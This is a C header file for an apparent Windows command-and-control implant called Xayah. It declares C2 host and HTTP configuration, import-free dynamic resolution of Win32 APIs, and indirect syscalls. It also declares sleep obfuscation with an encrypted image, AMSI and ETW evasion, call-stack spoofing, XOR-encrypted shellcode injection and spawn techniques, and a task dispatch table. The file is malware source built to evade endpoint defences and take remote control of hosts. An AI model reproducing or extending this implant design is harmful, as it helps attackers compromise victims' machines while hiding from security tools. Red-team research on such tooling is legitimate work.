#ifndef XAYAH_H
#define XAYAH_H

#include <windows.h>
#include <iptypes.h>
#include <iphlpapi.h>
#include <winhttp.h>

#include <Macros.h>
#include <Native.h>
#include <Crypt.h>
#include <Syscall.h>
#include <Tasks.h>
#include <Memory.h>
#include <Inject.h>

/* ------------------------------------------------------------------ */
/* Protocol constants                                                  */
/* ------------------------------------------------------------------ */

#define XAYAH_MAGIC     0x58415941UL  /* 'XAYA' big-endian */

/* ------------------------------------------------------------------ */
/* Network configuration: defined here because used inside INSTANCE   */
/* ------------------------------------------------------------------ */

typedef struct _HOST_DATA {
    LPWSTR            Host;
    DWORD             Port;
    BOOL              Secure;
    DWORD             Failed;
    struct _HOST_DATA *Next;
} HOST_DATA, *PHOST_DATA;

/* ------------------------------------------------------------------ */
/* Maximum number of registered tasks                                  */
/* ------------------------------------------------------------------ */

#define XAYAH_MAX_TASKS 16

/* ------------------------------------------------------------------ */
/* INSTANCE: central structure allocated on the heap                  */
/* ------------------------------------------------------------------ */

typedef struct _INSTANCE {

    /* ---- Session ---- */
    struct {
        PVOID   BaseMemory;
        SIZE_T  BaseSize;
        UINT32  AgentID;
        BOOL    Connected;
        PVOID   MetaData; /* check-in buffer (reused) */
        PVOID   TaskGet;  /* TASKGET buffer  (reused) */
    } Session;

    /* ---- Configuration ---- */
    struct {
        PHOST_DATA  Hosts;
        DWORD       MaxRetryFailures;
        LPWSTR      Method;
        LPWSTR     *Uris;
        LPWSTR     *Headers;
        LPWSTR      UserAgent;
    } Config;

    /* ---- Win32 function pointers (typed, no imports) ---- */
    struct {
        /* Kernel32 */
        FN_VirtualProtect        VirtualProtect;
        FN_GetComputerNameExA    GetComputerNameExA;
        FN_GetModuleFileNameA    GetModuleFileNameA;
        FN_WaitForSingleObjectEx WaitForSingleObjectEx;
        FN_GetModuleHandleA      GetModuleHandleA;
        FN_GetCurrentProcessId   GetCurrentProcessId;
        FN_LoadLibraryA          LoadLibraryA;
        FN_GetProcAddress        GetProcAddress;
        FN_FreeLibrary           FreeLibrary;
        FN_CreatePipe            CreatePipe;
        FN_CreateProcessA        CreateProcessA;
        FN_ResumeThread          ResumeThread;
        FN_CreateFileA           CreateFileA;
        FN_ReadFile              ReadFile;
        FN_CloseHandle           CloseHandle;
        FN_PeekNamedPipe         PeekNamedPipe;
        FN_TerminateProcess      TerminateProcess;
        FN_GetCurrentDirectoryA  GetCurrentDirectoryA;
        FN_SetCurrentDirectoryA  SetCurrentDirectoryA;
        FN_FindFirstFileA        FindFirstFileA;
        FN_FindNextFileA         FindNextFileA;
        FN_FindClose             FindClose;

        /* msvcrt (BeaconPrintf / BeaconFormatPrintf) */
        FN_vsnprintf             vsnprintf;

        /* Advapi32 */
        FN_GetUserNameA          GetUserNameA;
        FN_GetTokenInformation   GetTokenInformation;

        /* Iphlpapi */
        FN_GetAdaptersInfo       GetAdaptersInfo;

        /* Ntdll: heap, loader, version
         * NtProtectVirtualMemory and NtDelayExecution are invoked via
         * indirect syscall stubs (SysNtProtectVirtualMemory /
         * SysNtDelayExecution): not stored here. */
        FN_RtlAllocateHeap         RtlAllocateHeap;
        FN_RtlReAllocateHeap       RtlReAllocateHeap;
        FN_RtlFreeHeap             RtlFreeHeap;
        FN_RtlGetVersion           RtlGetVersion;
        FN_LdrLoadDll              LdrLoadDll;
        FN_LdrGetProcedureAddress  LdrGetProcedureAddress;

        /* WinHTTP */
        FN_WinHttpOpen              WinHttpOpen;
        FN_WinHttpConnect           WinHttpConnect;
        FN_WinHttpOpenRequest       WinHttpOpenRequest;
        FN_WinHttpSetOption         WinHttpSetOption;
        FN_WinHttpSendRequest       WinHttpSendRequest;
        FN_WinHttpReceiveResponse   WinHttpReceiveResponse;
        FN_WinHttpAddRequestHeaders WinHttpAddRequestHeaders;
        FN_WinHttpReadData          WinHttpReadData;
        FN_WinHttpQueryDataAvailable WinHttpQueryDataAvailable;
        FN_WinHttpCloseHandle       WinHttpCloseHandle;

        /* Direct ntdll pointers (for sleep obfuscation while image is encrypted) */
        PVOID NtProtectDirect;
        PVOID NtDelayDirect;
        PVOID NtAllocateDirect;
        PVOID NtFreeDirect;

    } Win32;

    /* ---- Loaded modules ---- */
    struct {
        PVOID Kernel32;
        PVOID Ntdll;
        PVOID Advapi32;
        PVOID Iphlpapi;
        PVOID WinHttp;
    } Modules;

    /* ---- Evasion runtime (heap: never .bss, shellcode has no .bss) ---- */
    struct {
        PVOID SpoofGadget;
        PVOID AmsiScan;
        PVOID EtwWrite;
        PVOID VehHandle;
        PVOID GetThreadContext;
        PVOID SetThreadContext;
        PVOID GetCurrentThread;
    } Evasion;

    /* ---- Miscellaneous ---- */
    PVOID  ProcessHeap;
    PTEB   Teb;
    DWORD  Sleep; /* ms */

    /* ---- Loadable shellcode techniques (XOR at rest) ---- */
    struct {
        PINJECT_TECH Inject;
        SIZE_T       InjectLength;
        PSPAWN_TECH  Spawn;
        SIZE_T       SpawnLength;
        UINT32       InjectKey[ 4 ];
        UINT32       SpawnKey[ 4 ];
        UINT32       Rng;
    } Shellcode;

    /* ---- Task dispatch table ---- */
    XTASK  Tasks[ XAYAH_MAX_TASKS ];

} INSTANCE, *PINSTANCE;

/* ------------------------------------------------------------------ */
/* Lifecycle functions                                                 */
/* ------------------------------------------------------------------ */

VOID XayahMain( VOID );
BOOL XayahInit( VOID );
VOID XayahMetaData( VOID );
VOID XayahConfig( VOID );
VOID XayahRoutine( VOID );
VOID XayahExit( VOID );

BOOL ProcessElevated( VOID );

/* Evasion (Sleep / Spoof / AMSI-ETW) */
BOOL EvasionInit( VOID );
VOID XayahSleep( DWORD Milliseconds );

#endif /* XAYAH_H */
